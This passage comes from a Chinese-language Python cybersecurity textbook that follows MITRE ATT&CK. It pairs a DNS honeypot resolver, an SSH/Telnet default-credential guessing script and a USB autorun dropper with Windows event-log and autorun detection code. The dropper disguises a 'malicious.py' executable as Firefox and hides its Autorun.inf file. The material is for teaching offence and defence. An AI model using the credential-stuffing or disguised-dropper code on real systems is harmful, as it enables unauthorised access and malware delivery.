解决此问题的一种方法是不要在 DNS 条目中放置潜在的敏感信息，只暴露你希望公开可见的系统。另一个选择是主动利用 DNS 进行欺骗。

以下代码清单中的代码文件 `HoneyResolver.py`（也可在本章的下载文件中找到）采用了第二种方法。`HoneyResolver` 的目标是充当一个 DNS 服务器，为真实的子域名提供正确的响应，但将其他子域名的查询指向一个蜜罐。

### HoneyResolver.py

```python
from dnslib import *
from dnslib.server import DNSServer

host="localhost"
port = 8053

subdomains = {
    "www.": "10.0.0.1",
    "smtp.": "10.0.0.2"
}
domain = "example.com"
honeyip = "10.0.0.0"

blocked = {}

class HoneyResolver:
    def resolve(self,request,handler):
        subdomain = str(request.q.qname.stripSuffix(domain+"."))
        if subdomain in subdomains:
            reply = request.reply()
            ip = subdomains[subdomain]
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A(ip)))
        else:
            reply = request.reply()
            reply.add_answer(RR(
                rname=request.q.qname,
                rtype=QTYPE.A,
                rclass=1,
                ttl=300,
                rdata=A(honeyip)))
        return reply

resolver = HoneyResolver()
server = DNSServer(resolver,port=port,address=host)
server.start_thread()
while True:
    time.sleep(5)
server.stop()
```

HoneyResolver 使用 Python 的 dnslib 实现了一个简单的 DNS 服务器。dnslib 包含一个 DNSServer 类，它接受一个 Resolver 类并将任何 DNS 请求发送给该 `Resolver` 进行处理。创建服务器后，可以通过调用 `start_thread` 启动它，并且它将一直运行直到调用 `stop`。在这种情况下，循环（循环条件为 `True`）运行服务器，直到用户终止它。

### 处理 DNS 请求

`HoneyResolver` 类处理所有对 DNS 服务器的查询。`dnslib` 对 `Resolver` 的唯一要求是它包含一个用于此目的的 `resolve` 函数。

全局变量 `subdomains` 为域名 `example.com` 定义了几个有效的子域名。到 `www.example.com` 的流量应路由到 IP 地址 `10.0.0.1`，而到 `smtp.example.com` 的请求应发送到 `10.0.0.2`。对任何其他子域名的请求都应发送到蜜罐的 IP 地址 `10.0.0.0`。

为了确定请求是否针对有效的子域名，`HoneyResolver` 需要查找请求的域名。此值存储在 `request.q.qname` 中，其类型为 `DNSLabel`。对于对 `www.` 子域名的请求，它将包含值 `www.example.com.`（注意末尾的句点）。

`DNSLabel` 中的 `stripSuffix` 函数允许我们从子域名末尾移除 `example.com.`。这将 `www.example.com.` 转换为 `www.`，这是存储在 `subdomains` 中的值。使用 `in` 将结果与字典 `subdomains` 的键进行比较，可以确定请求是否针对有效的子域名。

### 构建 DNS 响应

对有效子域名的请求和指向蜜罐的请求之间的唯一区别是返回给客户端的 IP 地址。对于对有效域名的请求，此 IP 地址可以在 `subdomains` 中查找。对于蜜罐域名，所有请求都使用相同的 IP 地址。

## 运行代码

在前面的示例中，我们使用了 Google DNS 服务器进行查询。现在，我们需要配置 `DNSExploration` 以使用 `HoneyResolver` 作为其 DNS 服务器。

```python
res.nameservers = ["127.0.0.1"]
res.port = 8053
domain = "example.com"
nums = False
```

上面的代码片段展示了对 `DNSExploration` 代码所做的必要修改，前提是两个脚本都在同一台机器上运行。DNS 解析器使用的名称服务器应设置为回环地址（`127.0.0.1`），端口应更改为 `HoneyResolver` 所使用的端口（`8053`）。此外，域名应设置为 `example.com`，并且 `nums` 应设置为 `False` 以禁用子域名搜索。

进行这些更改后，启动 `HoneyResolver`，然后在同一台机器上的另一个终端中执行 `DNSExploration`。这应该会产生以下结果：

```
>python DNSExploration.py
www.example.com: ['10.0.0.1']
mail.example.com: ['10.0.0.0']
remote.example.com: ['10.0.0.0']
blog.example.com: ['10.0.0.0']
webmail.example.com: ['10.0.0.0']
server.example.com: ['10.0.0.0']
ns.example.com: ['10.0.0.0']
smtp.example.com: ['10.0.0.2']
pop.example.com: ['10.0.0.0']
imap.example.com: ['10.0.0.0']
admin.example.com: ['10.0.0.0']
secure.example.com: ['10.0.0.0']
...
```

`HoneyResolver` 被配置为将 `www.` 和 `smtp.` 子域名分别解析到 `10.0.0.1` 和 `10.0.0.2`。如前所述，所有其他子域名都应重定向到位于 `10.0.0.0` 的蜜罐。

## 总结

MITRE ATT&CK 框架的 Pre-ATT&CK 部分描述了攻击者在网络攻击生命周期的准备阶段可以采取的行动。这包括侦察和资源开发。

本章深入探讨了侦察战术中的主动扫描和搜索开放技术数据库技术。主动扫描的代码示例展示了一个端口扫描器以及旨在击败它的代码，而搜索开放技术数据库的代码则利用 DNS 基础设施进行侦察和欺骗。

## 建议练习

1.  `PortScan.py` 中的 `SYNScan` 函数目前仅根据是否返回 SYN/ACK 数据包来检查端口是否开放。修改代码以区分关闭的端口（返回 RST）和被防火墙过滤的端口（不返回任何内容）。
2.  目前，`PortScan.py` 实现了 SYN 和 DNS 扫描。修改它以包含其他类型的扫描，例如 ACK 和 XMAS 扫描。
3.  修改 `DNSExploration.py`，使其按 IP 地址而非域名对结果进行分组。这有助于识别组织内具有多种功能的系统。
4.  目前 `HoneyResolver.py` 使得区分真实和虚假结果变得容易，因为所有虚假结果都解析到相同的 IP 地址。修改代码，仅为某些虚假子域名分配唯一的 IP 地址进行解析。
5.  `HoneyResolver.py` 仅发送包含 A 记录的响应，这对于某些请求是不合适的。扩展代码，为每个请求发送正确类型的记录。

# 第 2 章
## 获取初始访问权限

在[第 1 章](第 1 章)“实现 Pre-ATT&CK 目标”中，我们讨论了攻击者如何进行侦察并开发实施攻击所需的资源。在规划攻击并部署这些资源之后，下一个合乎逻辑的步骤是尝试获取对目标环境的访问权限。

这一目标在 MITRE ATT&CK 框架的初始访问战术中进行了描述。如[图 2.1](图 2.1) 所示，该战术包含九种技术，详细说明了攻击者实现初始访问的各种方式。

![](img/9ee6ebb7ef7c03336437471946d072b1_37_0.png)

**图 2.1**：MITRE ATT&CK：初始访问

在本章中，我们将重点关注其中的两种技术：有效账户和通过可移动介质复制。示例 Python 代码将演示如何使用 Python 来设置或执行这些攻击，以及防御者如何使用 Python 来防御这些攻击。

本章的代码示例存档可在 [https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- TestDefaultCredentials.py
- ValidAccountDetection.py
- AutorunSetup.py
- AutorunDetection.py

## 有效账户

初始访问战术中的有效账户技术利用了用户账户和机器账户必须存在于目标系统上的事实。如果攻击者能够猜测或以其他方式获知这些账户的凭据，他们就可以通过以合法用户身份进行身份验证来轻松获取系统访问权限。

在本节中，我们将假设攻击者知道目标系统上的一组默认账户。这并非一个不合理的假设，因为大多数操作系统或设备制造商都会在其系统中包含某些账户。例如，Windows 机器可能有一个 Administrator 账户，Linux 包含一个 root 账户，而物联网设备制造商可能会在其设备中嵌入特定于供应商的账户。

如果用户没有——或者不能——禁用或更改这些账户的密码，简单的 Google 搜索就可以揭示设备的默认凭据，并允许访问这些设备。这种攻击技术正是 Mirai 僵尸网络及其许多后代能够访问数以万计易受攻击设备的原因。

## 发现默认账户

对有效账户和默认账户的测试最好通过网络进行。几种不同的协议允许远程访问计算机，包括 RDP、SSH 和 Telnet。FTP、SMTP 和许多网站需要用户身份验证才能访问受保护的功能。使用这些系统的身份验证门户，攻击者可以测试一组凭据对于特定设备是否有效。

## TestDefaultCredentials.py

```python
import paramiko
import telnetlib
import socket

def SSHLogin(host,port,username,password):
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(host,port=port,username=username,password=password)
        ssh_session = ssh.get_transport().open_session()
        if ssh_session.active:
            print("SSH login successful on %s:%s with username %s and password %s" % (host,port,username,password))
            ssh.close()
    except:
        print("SSH login failed %s %s" % (username,password))

def TelnetLogin(host,port,username,password):
    tn = telnetlib.Telnet(host,port,timeout=1)
    tn.read_until(b"login: ")
    tn.write((username + "\n").encode("utf-8"))
    tn.read_until(b"Password: ")
    tn.write((password + "\n").encode("utf-8"))
    try:
        result = tn.expect([b"Last login"])
        if (result[0]> 0):
            print("Telnet login successful on %s:%s with username %s and password %s" % (host,port,username,password))
            tn.close()
    except (EOFError,socket.timeout):
        print("Telnet login failed %s %s" % (username,password))

host = "127.0.0.1"
sshport = 2200
telnetport = 23
with open("defaults.txt","r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
```

## 访问默认凭据列表

`TestDefaultCredentials` 的目标是确定目标系统上的账户是否使用了常见凭据。我们测试的凭据对是从名为 `defaults.txt` 的文件中读取的，该文件位于以下代码片段中 Python 代码的 `main` 部分：

```
with open("defaults.txt","r") as f:
    for line in f:
        vals = line.split()
        username = vals[0].strip()
        password = vals[1].strip()
```

在此代码片段中，我们通过调用 `open()` 函数打开一个指向 `defaults.txt` 的只读句柄，并将其命名为 `f`。这使我们能够在 `for` 循环中遍历文件的每一行。

此文件中的凭据格式为“用户名 密码”。`for` 循环中对 `split()` 的调用使用空格作为分隔符将用户名和密码分开。在调用 `strip()` 移除任何不必要的空白后，结果存储在 `username` 和 `password` 变量中。

## 在 Python 中启动 SSH 连接

SSH 代表 **安全外壳**，是一种加密客户端与服务器之间所有通信的协议。用户可以使用用户名和密码，或使用服务器信任的 RSA 密钥对向 SSH 服务器进行身份验证。

在此示例中，我们将使用 `paramiko` 库来处理 SSH 连接的机制。在 `SSHLogin` 函数中调用 `paramiko.SSHClient()` 会设置一个 SSH 客户端实例。下一行代码表示，如果服务器的公钥不被我们的计算机信任，则应自动将其添加到受信任密钥列表中。

接下来，调用我们 `SSHClient` 实例中的 `connect` 函数允许我们测试一组潜在的凭据。创建会话（称为 `ssh_session`）后，我们可以测试是否猜对了正确的凭据集。

运行此函数时，我们可能会遇到三种情况之一。如果我们拥有正确的凭据，我们应该能够成功登录。如果不正确，登录应该失败。然而，也有可能发生使测试无效的错误（例如互联网连接中断）。

前两种情况通过检查我们 SSH 会话的 `active` 变量的值来处理。如果会话处于活动状态，说明我们识别出了正确的凭据，并相应地打印结果。如果会话不处于活动状态，则凭据不正确，不打印任何内容。

`except` 块处理最后一种情况，即发生错误且测试无效。在这种情况下，代码会打印出针对该特定用户名和密码的登录尝试失败。这使得可以对该凭据集进行后续测试，以尝试确定它们是否有效。

## 在 Python 中执行 Telnet 查询

SSH 协议旨在取代不安全的 Telnet 协议。两者执行相同的工作，但 SSH 提供比 Telnet 更强的身份验证和数据保护。然而，尽管存在安全问题，Telnet 仍被一些系统使用，例如物联网设备。

图 2.2 显示了 Wireshark 中 Telnet 身份验证流的一个片段。虽然某些数据包的内容不可打印，但身份验证信息清晰可见。Telnet 协议使用 `login:` 提示输入用户名，然后使用 `Password:` 请求密码。

![](img/9ee6ebb7ef7c03336437471946d072b1_43_0.png)

**图 2.2：** Telnet 身份验证示例

这些提示使得使用 Python 的 `telnetlib` 库实现 Telnet 客户端变得容易。设置好 Telnet 客户端实例后，我们可以使用 `read_until()` 函数读取服务器发送的数据，直到收到特定响应。在第一个提示（`login:`）处，我们提供用户名；在第二个提示（`Password:`）处，我们输入密码。

此时，我们可能拥有一个有效的 Telnet 会话，但我们需要检查。为此，我们可以利用 Telnet 服务器的另一个常见特性。如 **图 2.2** 所示，许多服务器会说明上次成功登录的时间（假设之前发生过 Telnet 登录）。`expect` 函数允许我们从服务器消费数据，直到看到短语 `Last login`。`expect` 函数返回该短语在服务器发送的数据中的索引，因此非负结果表示我们找到了它。如果是这种情况，我们打印一条成功消息。否则，凭据不正确，连接将在一秒后超时，并打印一条失败消息。

与 SSH 客户端一样，有可能出现问题。例如，我们可能正在尝试连接到一个使用 `user:` 而不是 `login:` 来提示输入用户名的 Telnet 服务器。如果是这种情况，我们对 `read_until()` 的调用将永远不会触发。

如果是这种情况，我们将读取到服务器发送的数据末尾，并继续寻找更多数据，从而触发超时或文件结束（EOF）异常。在这种情况下，`TelnetLogin` 函数将打印一个类似于 `SSHLogin` 的错误，表明需要进一步测试。

## 运行代码

`TestDefaultCredentials` 旨在确定 SSH 或 Telnet 服务器是否允许使用一组默认凭据之一进行身份验证。要使代码成功运行，必须运行这些服务器。这在 Linux 系统上最容易实现，可以通过包管理器安装和启用 SSH 和 Telnet。

在运行 SSH 和 Telnet 服务器的系统上，如果存在一个用户账户，其凭据在 `defaults.txt` 中，运行 `TestDefaultCredentials` 将产生类似于以下内容的输出：

```
>python TestDefaultCredentials.py
SSH login successful on 127.0.0.1:22 with username user1 and password Password!123
Telnet login successful on 127.0.0.1:23 with username user1 and password Password!123
```

如图所示，代码将打印出任何产生成功登录的凭据。在此示例中，凭据 `user1` 和 `Password!123` 被 SSH 和 Telnet 服务器都接受了。

## 防御者的账户监控

前面的示例演示了如何使用 Python 通过远程登录服务测试默认凭据或其他已泄露凭据的使用情况。在本节中，我们将探讨防御者如何使用 Python 检测 Windows 登录尝试。

## ValidAccountDetection.py

```
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID):
    logs = []
    h = win32evtlog.OpenEventLog(server,logtype)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectBruteForce():
    failures = {}
    events = QueryEventLog(4625)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            account = event.StringInserts[1]
            if account in failures:
                failures[account] += 1
            else:
                failures[account] = 1
    for account in failures:
        print("%s: %s failed logins" %
(account,failures[account]))

def CheckDefaultAccounts():
    with open("defaults.txt","r") as f:
        defaults = [[x for x in line.split(' ')][0] for
line in f]
    with open("allowlist.txt","r") as f:
        allowed = f.read().splitlines()

    events = QueryEventLog(4624)
    for event in events:
        if event.StringInserts[8] == ["10","3"]:
            if event.StringInserts[5] in defaults:
                if event.StringInserts[18] not in allowed:
                    print("Unauthorized login to %s from
%s" %
```

(event.StringInserts[5],event.StringInserts[18]))

DetectBruteForce()
CheckDefaultAccounts()

代码示例 `ValidAccountDetection.py` 使用 Windows 事件日志来检测针对特定账户的失败登录尝试。在凭据填充攻击中，攻击者会尝试许多不同的凭据对，这些失败的登录尝试会很常见。

该代码还使用事件日志来测试对默认账户或其他受控访问账户的未授权访问。例如，某个特定账户可能只允许从特定的 IP 地址或一组 IP 地址进行合法访问，任何其他登录尝试都会自动被视为可疑。

## Windows 事件日志简介

Windows 在多个不同的日志文件中记录各种不同的事件。在本例中，我们将重点关注安全日志。可以使用 Windows 操作系统自带的事件查看器访问此日志。

Windows 为每种事件类型分配了代码，可以使用这些代码搜索和筛选事件日志。在本练习中，我们主要关注两个事件代码：

- **4624**：成功的登录尝试
- **4625**：失败的登录尝试

[图 2.3](Figure 2.3) 显示了一个成功的登录尝试（代码 4624）的 Windows 事件日志示例。如图所示，此日志条目包含大量关于事件的信息，包括目标用户名（Administrator）、域名等。

## 事件属性 - 事件 4624，Microsoft Windows 安全审核。

常规详细信息

● 友好视图 ○ XML 视图

- 系统
- EventData
    - SubjectUserSid S-1-5-18
    - SubjectUserName EC2AMAZ-DLO387C$
    - SubjectDomainName WORKGROUP
    - SubjectLogonId 0x3e7
    - TargetUserSid S-1-5-21-3210858599-3329808209-3984029001-500
    - TargetUserName Administrator
    - TargetDomainName EC2AMAZ-DLO387C
    - TargetLogonId 0x23b2f8
    - LogonType 10
    - LogonProcessName User32
    - AuthenticationPackageName Negotiate
    - WorkstationName EC2AMAZ-DLO387C
    - LogonGuid {00000000-0000-0000-0000-000000000000}
    - TransmittedServices -
    - LmPackageName -
    - KeyLength 0
    - ProcessId 0x458
    - ProcessName C:\Windows\System32\svchost.exe
    - IpAddress 97.126.53.119
    - IpPort 0
    - ImpersonationLevel %%1833
    - RestrictedAdminMode %%1843
    - TargetOutboundUserName -
    - TargetOutboundDomainName -
    - VirtualAccount %%1843
    - TargetLinkedLogonId 0x0
    - ElevatedToken %%1842

复制

关闭

**图 2.3**：Windows 事件日志示例

对于此事件，一个值得关注的字段是 *LogonType*。Windows 为不同类型的登录事件分配了不同的代码。[表 2.1](Table 2.1) 列出了登录类型及其含义。

## 表 2.1：Windows 登录类型

| 登录类型 | 登录标题 | 描述 |
| :--- | :--- | :--- |
| 0 | 系统 | 仅由系统账户使用，例如在系统启动时。 |
| 2 | 交互式 | 用户登录到此计算机。 |
| 3 | 网络 | 用户或计算机从网络登录到此计算机。 |
| 4 | 批处理 | 批处理登录类型由批处理服务器使用，进程可能代表用户执行而无需其直接干预。 |
| 5 | 服务 | 服务由服务控制管理器启动。 |
| 7 | 解锁 | 此工作站已解锁。 |
| 8 | 网络明文 | 用户从网络登录到此计算机。用户的密码以其未哈希的形式传递给身份验证包。所有内置身份验证包在通过网络发送凭据之前都会对其进行哈希处理。凭据不会以明文（也称为 cleartext）形式在网络上传输。 |
| 9 | 新凭据 | 调用方克隆了其当前令牌，并为出站连接指定了新的凭据。新的登录会话具有相同的本地标识，但对其他网络连接使用不同的凭据。 |
| 10 | 远程交互式 | 用户使用终端服务或远程桌面远程登录到此计算机。 |
| 11 | 缓存交互式 | 用户使用存储在本地计算机上的网络凭据登录到此计算机。未联系域控制器来验证凭据。 |
| 12 | 缓存远程交互式 | 与远程交互式相同。用于内部审核。 |
| 13 | 缓存解锁 | 工作站登录。 |

在本练习中，我们主要关注登录类型 10 `RemoteInteractive` 和登录类型 3 `Network`。这表明有人使用 RDP 或类似方法远程认证到目标设备。

RDP 是凭据填充攻击和横向移动中常用的工具，因为它暴露了一个身份验证门户，并在成功认证后提供对目标系统的深度访问。在查找对特殊账户的无效访问时，我们将筛选这些登录类型。

## 在 Python 中访问事件日志

来自 `pywin32` Python 模块的 `win32evtlog` 库使得在 Python 中访问和查看事件日志成为可能。`QueryEventLog` 函数使用此库从安全日志中提取事件数据，以供程序中的其他函数进行分析。

要成功查询 Windows 事件日志，我们需要了解一些关键信息，包括以下内容：

- **服务器：** Windows 允许本地或远程访问事件日志。在本例中，我们将使用 `server` 值 `localhost` 查询本地日志。
- **日志类型：** Windows 有几个不同的日志文件。要监控身份验证数据，我们需要 `Security` 日志。
- **标志：** 标志定义了我们希望如何读取日志数据。使用 `EVENTLOG_FORWARDS_READ` 和 `EVENTLOG_SEQUENTIAL_READ`。

有了这些信息，我们就可以调用 `OpenEventLog()` 并开始读取其内容。对 `ReadEventLog()` 的调用被放置在一个无限循环中，因为我们一次只能读取少量记录。当没有剩余条目时（导致 `events` 为 `False`），循环终止。

`QueryEventLog` 的目标是筛选并提取具有特定事件 ID 的条目。`DetectBruteForce` 将使用事件 ID `4625` 来查找失败的登录尝试，而 `CheckDefaultAccounts` 则搜索事件 ID 为 `4624` 的成功登录。

## 检测失败的登录尝试

调用 `QueryEventLog` 为 `DetectBruteForce` 提供了一个表示失败登录尝试的日志条目列表。下一阶段是确定这些尝试是表示凭据填充尝试，还是用户尝试输入密码时的拼写错误。

为此，`DetectBruteForce` 统计每个用户账户的失败登录尝试次数。此过程的第一步是识别哪些登录尝试是针对用户账户的，哪些不是。

[图 2.4](Figure 2.4) 显示了一个失败登录尝试的示例日志。`EventData` 字段中的值在 Python 中称为 `StringInserts`。

![img/9ee6ebb7ef7c03336437471946d072b1_52_0.png](img/9ee6ebb7ef7c03336437471946d072b1_52_0.png)

**图 2.4：** 失败的登录尝试

我们需要确定登录尝试是针对哪个用户账户的。此值存储在 `TargetUserName` 中，它是第六个 `EventData` 字段或 `StringInserts[5]`。代码使用一个以用户名为索引的 Python 字典来存储失败登录的计数。如果事件记录是某个账户的首次失败登录实例，则会创建一个新的字典条目。否则，相应字典条目中的值会递增。

在函数结束时，会打印每个用户的失败登录尝试次数。根据此值，管理员可以确定对给定账户的失败登录尝试是表明攻击，还是可以归因于简单的错误。

## 识别对默认账户的未授权访问

除了检测尝试的凭据填充攻击外，`ValidAccountDetection` 还会查找对某些账户的未授权访问。访问尝试的有效性是基于 IP 地址允许列表来确定的。

在加载默认账户列表和允许列表，并查询事件 ID 为 4624 的事件日志后，`CheckDefaultAccounts` 对这些日志条目执行一系列检查，包括以下内容：

- **StringInserts[8]：** 此值存储登录类型值。检查值 3 和 10 是查找“网络”或“远程交互式”会话，例如通过 RDP 的登录尝试。
- **StringInserts[5]：** 此值存储用户名。代码检查这是否在默认/受限账户列表中。
- **StringInserts[18]：** 此值存储发起登录尝试的 IP 地址。如果此值不在允许列表中，则登录尝试是未授权的。

如果某个特定的日志条目通过了所有这三项检查，则它是对受保护账户的未授权登录。在这种情况下，代码会向用户报告此事实。

## 运行代码

现在我们已经了解了 `ValidAccountDetection` 的功能，运行它以产生类似于以下的输出。由于访问 Windows 事件日志所需的权限，此代码必须在管理员命令提示符下运行。

## 通过可移动介质进行复制

利用有效的用户账户，攻击者可以通过网络访问目标系统。虽然这种攻击向量有效且被广泛使用，但它也可能被基于网络的安全解决方案检测和阻止。

另一种获取初始访问权限的方法是使用可移动介质，如USB驱动器、CD/DVD等。当用户将可移动介质插入驱动器时，介质上的恶意内容可能会在其计算机上运行。

## 利用自动运行功能

过去，Windows操作系统默认启用自动运行功能。这使得在这些设备上分发的软件更加用户友好，因为当驱动器插入计算机时，主应用程序会自动运行。

然而，同样的功能也可能被滥用，通过可移动介质传播恶意软件。因此，Windows操作系统默认禁用自动运行功能。

对于运行旧版操作系统或用户决定启用自动运行功能的计算机，自动运行仍然是一个可行的感染向量。在自动运行被禁用的情况下，一个足够诱人的文件名可能会诱使用户自己执行恶意软件。

## AutorunSetup.py

```python
import PyInstaller.__main__
import shutil
import os

filename = "malicious.py"
exename = "benign.exe"
icon = "Firefox.ico"
pwd = "X:"
usbdir = os.path.join(pwd,"USB")

if os.path.isfile(exename):
    os.remove(exename)

# Create executable from Python script
PyInstaller.__main__.run([
    "malicious.py",
    "--onefile",
    "--clean",
    "--log-level=ERROR",
    "--name="+exename,
    "--icon="+icon
])

# Clean up after Pyinstaller
shutil.move(os.path.join(pwd,"dist",exename),pwd)
shutil.rmtree("dist")
shutil.rmtree("build")
shutil.rmtree("__pycache__")
os.remove(exename+".spec")

# Create Autorun File
with open("Autorun.inf","w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
    o.write("Action=Start Firefox Portable\n")
    o.write("Label=My USB\n")
    o.write("Icon="+exename+"\n")

# Move files to USB and set to hidden
shutil.move(exename,usbdir)
shutil.move("Autorun.inf",usbdir)
os.system("attrib +h ""+os.path.join(usbdir,"Autorun.inf")+"""")
```

示例代码 `AutorunSetup.py` 使用Python从Python脚本创建一个恶意可执行文件，并为其生成一个自动运行文件。然后，这些文件被移动到指定的USB目录。

## 将Python脚本转换为Windows可执行文件

Python是一种解释型语言，这意味着Python代码需要解释器才能执行。虽然Python是一种常用的语言，但它并未默认随Windows分发，因此我们不能假设目标系统已安装Python。

Python的 `pyinstaller` 包解决了这个问题。它允许将Python脚本打包为Windows可移植可执行文件。这包括在文件中包含代码副本及其所有所需的库，使其能够在任何Windows系统上运行。

`AutorunSetup` 使用 `pyinstaller` 将恶意Python脚本转换为可执行文件。这是通过调用 `PyInstaller.__main__.run` 并传递以下参数来实现的：

- `malicious.py`：这是要转换为可执行文件的Python源文件。
- `--onefile`：这指定输出应为一个单独的、自包含的可执行文件。
- `--clean`：这会在构建可执行文件之前清除 `pyinstaller` 的缓存并删除临时文件。
- `--log-level=ERROR`：这表示在 `pyinstaller` 运行期间，只应将错误级别的日志消息打印到终端。
- `--name=exename`：这指定生成的可执行文件的名称应设置为 `exename`（`benign.exe`）中的值。
- `--icon=icon`：这设置生成的可执行文件的显示图标（Mozilla Firefox徽标）。

运行此代码会生成一个自包含的可执行文件，该文件运行关联Python文件中的代码。此可执行文件可用作自动运行脚本的目标或用于社会工程攻击。通过使可执行文件看起来像可信赖的东西（如Mozilla Firefox），攻击者可以增加用户点击并运行代码的可能性。

## 生成自动运行文件

Windows自动运行使用名为 `Autorun.inf` 的文件来定义自动运行程序应执行的操作。该文件具有类似以下示例的固定格式：

```
(Autorun)
Open=benign.exe
Action=Start Firefox Portable
Label=My USB
Icon=benign.exe
```

前面的文件指定，当USB驱动器插入计算机时，应自动运行 `benign.exe`，并且自动播放对话框应显示“Start Firefox Portable”。在Windows资源管理器中，USB驱动器应标记为“My USB”，并应使用 `benign.exe` 中的图标，而不是标准驱动器图标。

`AutorunSetup` 使用以下代码片段创建此 `Autorun.inf` 文件：

```python
with open("Autorun.inf","w") as o:
    o.write("(Autorun)\n")
    o.write("Open="+exename+"\n")
    o.write("Action=Start Firefox Portable\n")
    o.write("Label=My USB\n")
    o.write("Icon="+exename+"\n")
```

此代码片段打开一个文件进行写入，并使用默认值和变量中包含的值逐行构建 `Autorun.inf` 文件。

## 设置可移动介质

创建 `Autorun.inf` 文件后，剩下的就是将其和生成的可执行文件放置在恶意可移动驱动器上。使用 `shutil.move`，代码将这些文件重新定位到 `usbdir` 中指定的驱动器位置。

该程序还采取额外步骤，使用命令 `os.system("attrib +h ""+os.path.join(usbdir,"Autorun.inf")+""")` 隐藏 `Autorun.inf` 文件。`os.system()` 函数允许在Windows命令提示符下执行代码。此代码使用 `attrib +h` 命令来隐藏 `Autorun.inf` 文件。

隐藏 `Autorun.inf` 文件的原因是众所周知自动运行不安全，并可能被滥用。如果计算机上禁用了自动运行，并且用户没有看到旨在自动运行它的 `Autorun.inf` 文件，他们可能更有可能点击恶意可执行文件。

## 运行代码

现在，尝试运行 `AutorunSetup.py`。执行此操作时，请将 `usbdir` 更改为您系统上存在的目录。

如果成功，此命令将不会产生任何输出。但是，在 `usbdir` 指示的位置，您应该看到类似图2.5的内容。

| 名称 | 修改日期 | 类型 | 大小 |
|---|---|---|---|
| Autorun.inf | 2021年7月15日 下午7:44 | 安装信息 | 1 KB |
| benign.exe | 2021年7月15日 下午7:44 | 应用程序 | 7,365 KB |

**图2.5**：USB目录

此图显示了带有Firefox图标的可执行文件 `benign.exe`。此外，`Autorun.inf` 图标是半透明的，表明它是隐藏的，并且仅因为Windows资源管理器设置为显示隐藏文件而可见。

## 检测自动运行脚本

上一节使用Windows自动运行将恶意软件传递到目标计算机。如果此计算机上启用了自动运行——或者用户执行了恶意文件——那么攻击者就获得了对目标系统的访问权限和代码执行权限。

```python
AutorunDetection.py
```

```python
import win32con
from win32api import GetLogicalDriveStrings
from win32file import GetDriveType
import os.path
import psutil

def GetRemovableDrives():
    driveStrings = GetLogicalDriveStrings()
    drives = [item for item in driveStrings.split("\x00")
if item]
    return [drive for drive in drives if
GetDriveType(drive) is win32con.DRIVE_REMOVABLE]

def CheckAutorun(drive):
    filename = drive+"Autorun.inf"
    if os.path.isfile(filename):
        print("Autorun file at %s" % filename)
        with open(filename,"r") as f:
            for line in f:
                if line.startswith("Open"):
                    ind = line.index("=")
                    return line[ind+1:].rstrip()
    else:
        return None

def DetectAutorunProcess(executable):
    for proc in psutil.process_iter():
        if executable == proc.name():
            print("Autorun file running with PID %d" %
proc.pid)

for drive in GetRemovableDrives():
    executable = CheckAutorun(drive)
    if executable:
        DetectAutorunProcess(executable)
```

代码文件 `AutorunDetection.py` 旨在帮助防御者识别和应对系统上自动运行的威胁。此代码确定可移动驱动器是否包含 `Autorun.inf` 文件，如果包含，则检查其指向的可执行文件是否在系统上运行。

## 识别可移动驱动器

识别可移动驱动器上 `Autorun.inf` 文件的第一步是识别连接到计算机的可移动驱动器。Python的`win32api` 和 `win32file` 包使得这成为可能。
`win32api` 包包含一个名为 `GetLogicalDriveStrings` 的函数。该函数将输出计算机上以 `NULL` 字符（`\x00`）分隔的驱动器标签列表。基于这些分隔符拆分此字符串，即可得到驱动器标签列表。
然而，此驱动器标签列表也包含本地驱动器，例如 `c:\` 驱动器。可以使用 `win32file` 中的 `GetDriveType` 函数来筛选可移动驱动器。如果 `GetDriveType` 的结果是 `win32con.DRIVE_REMOVABLE`，则表示的驱动器标签代表可移动介质。

## 查找自动运行脚本

在识别系统上的可移动驱动器后，下一步是查看它们是否包含自动运行脚本。这包括在可移动驱动器上查找 `Autorun.inf` 文件。
`CheckAutorun` 函数使用 `os.path.isfile` 函数来检查可移动驱动器上是否存在名为 `Autorun.inf` 的文件。如果存在，代码将解析该文件以确定当可移动介质加载时将执行哪个可执行文件。

## 检测自动运行进程

在识别出可移动驱动器上存在 `Autorun.inf` 文件并提取其目标可执行文件后，下一步是确定该目标可执行文件是否在系统上运行。`DetectAutorunProcess` 函数使用 `psutil` 包来完成此任务。
Python 的 `psutil` 包提供了与 Linux 系统上 `ps` 命令类似的功能。调用其 `process_iter()` 允许我们在 `for` 循环中遍历系统上的所有进程。对于每个进程，我们检查其名称是否与从 `Autorun.inf` 文件中提取的名称匹配。如果匹配，程序将打印该进程的进程 ID (PID)，以便进行进一步调查或终止。

## 运行代码

运行 `AutorunDetection` 将产生类似于以下内容的输出：

```
>python AutorunDetection.py
Autorun file at X:\Autorun.inf
Autorun file running with PID 6320
Autorun file running with PID 13912
```

该代码旨在检测 `Autorun.inf` 文件，识别它们指向的可执行文件，并确定该可执行文件任何运行实例的 PID。前面的输出显示在驱动器 `x:` 上检测到一个自动运行文件，并且与该可执行文件关联的几个进程当前正在系统上运行。

## 总结

MITRE ATT&CK 框架中的初始访问战术描述了入侵目标系统的潜在技术和攻击向量。此战术包含九种技术，包括有效账户和通过可移动介质复制。
本章探讨了如何使用 Python 来实现这两种技术以及如何防御它们。第一个示例演示了使用 Python 对 SSH 和 Telnet 服务器进行凭证填充攻击，以及如何使用 Windows 事件日志检测这些攻击。第二个示例探讨了使用 Python 和 Windows 的自动运行功能，以及如何识别使用自动运行启动的可执行文件和进程。

## 建议练习

1. `TestDefaultCredentials` 对 SSH 和 Telnet 服务器执行凭证填充攻击。修改代码以使其也适用于其他协议，例如 FTP 或 SMTP。
2. 目前，`ValidAccountDetection` 仅打印特定用户账户的失败登录尝试次数。修改代码以执行额外的行为分析，例如使用日志文件中的时间戳来检测突然的登录尝试爆发。
